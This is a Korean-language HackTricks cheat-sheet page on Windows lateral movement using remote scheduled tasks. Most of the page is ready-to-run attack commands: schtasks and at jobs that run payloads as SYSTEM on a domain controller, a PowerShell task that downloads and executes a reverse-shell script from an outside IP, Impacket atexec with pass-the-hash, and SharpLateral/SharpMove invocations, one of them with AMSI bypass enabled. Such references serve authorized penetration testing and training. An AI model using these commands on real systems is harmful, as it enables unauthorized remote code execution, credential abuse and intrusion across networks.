# AtExec / SchtasksExec

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="how-it-works"></span>작동 방식

Windows 호스트에 대한 관리자 권한이 있으면 운영자는 원격으로 예약된 작업을 만들고 시작할 수 있습니다. `/S` 옵션은 원격 호스트를 지정하고, `/U` 및 `/P`는 필요한 경우 작업을 만들 때 사용할 자격 증명을 제공하며, `/RU`는 작업을 실행할 계정을 지정합니다. `/TR`로 참조하는 명령은 원격 시스템에 있어야 합니다.<sup>[[1]](#references)</sup>

이전 버전의 `at` 명령은 Schedule 서비스가 실행 중일 때 원격 호스트에서 명령을 예약할 수도 있습니다. 예약된 작업은 서비스 계정(일반적으로 `SYSTEM`)으로 실행됩니다:<sup>[[5]](#references)</sup>

```cmd
at \\victim 23:00 shutdown -r
```

먼저 작업을 만든 다음 시작합니다:

```bash
schtasks /create /S <VICTIM> /TN <TASK_NAME> /TR C:\path\executable.exe /SC ONCE /ST 23:00 /RU SYSTEM
schtasks /run /S <VICTIM> /TN <TASK_NAME>
```

예:

```bash
schtasks /create /S dcorp-dc.domain.local /SC ONCE /ST 23:00 /RU SYSTEM /TN MyNewTask /TR C:\Windows\Temp\payload.exe
schtasks /run /S dcorp-dc.domain.local /TN MyNewTask
```

매주 반복되는 작업에는 유효한 주간 일정을 사용하고 요일을 명시적으로 지정합니다:

```cmd
schtasks /create /S dcorp-dc.domain.local /SC WEEKLY /D MON /ST 23:00 /RU SYSTEM /TN MyWeeklyTask /TR C:\Windows\Temp\payload.exe
schtasks /run /S dcorp-dc.domain.local /TN MyWeeklyTask
```

작업 동작에서 PowerShell을 직접 호출할 수도 있습니다. 다음 실습 예제는 스크립트를 다운로드하여 실행합니다. 페이로드는 평가를 위해 승인된 인프라에서만 호스팅하세요:

```cmd
schtasks /create /S dcorp-dc.domain.local /SC ONCE /ST 23:00 /RU SYSTEM /TN MyNewTask /TR "powershell.exe -NoProfile -Command \"IEX (New-Object Net.WebClient).DownloadString('http://192.0.2.10/InvokePowerShellTcp.ps1')\""
schtasks /run /S dcorp-dc.domain.local /TN MyNewTask
```

Impacket의 `atexec.py`는 작업 스케줄러 서비스를 통해 원격 명령 실행을 자동화하며 암호, NTLM 해시 또는 Kerberos 인증을 지원합니다.<sup>[[2]](#references)</sup>

```bash
atexec.py 'DOMAIN'/'USER':'PASSWORD'@'target_ip' whoami
```

### <span class="translation-source-anchor" id="impacket-atexec-via-smb"></span>SMB를 통한 Impacket `atexec`

작업 스케줄러를 통해 명령을 실행합니다(SMB를 통해 _\pipe\atsvc_ 사용).\
**kali**에서는 /usr/share/doc/python3-impacket/examples/에 있습니다.

```bash
./atexec.py [[domain/]username[:password]@]<targetName or address> "command"
./atexec.py -hashes <LM:NT> administrator@10.10.10.175 "whoami"
```

### <span class="translation-source-anchor" id="sharplateral-and-sharpmove"></span>SharpLateral 및 SharpMove

SharpLateral은 예약된 작업을 통한 실행 방식을 제공합니다:<sup>[[3]](#references)</sup>

```bash
SharpLateral schedule HOSTNAME C:\Users\Administrator\Desktop\malware.exe TaskName
```

SharpMove는 작업 스케줄러를 이용한 또 다른 구현을 제공합니다:<sup>[[4]](#references)</sup>

```bash
SharpMove.exe action=taskscheduler computername=remote.host.local command="C:\windows\temp\payload.exe" taskname=Debug amsi=true username=domain\\user password=password
```

자세한 정보는 [**여기에서 실버 티켓을 사용한 schtasks 사용법을 확인하세요**](../active-directory-methodology/silver-ticket.md#host).

테스트 작업은 사용 후 제거합니다:

```bash
schtasks /delete /S <VICTIM> /TN <TASK_NAME> /F
```

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Microsoft Learn - schtasks 만들기](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/schtasks-create)
- [2] [Fortra Impacket - atexec.py](https://github.com/fortra/impacket/blob/master/examples/atexec.py)
- [3] [SharpLateral](https://github.com/mertdas/SharpLateral)
- [4] [SharpMove](https://github.com/0xthirteen/SharpMove)
- [5] [Microsoft Learn - `at` 명령](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/at)

{{#include ../../banners/hacktricks-training.md}}
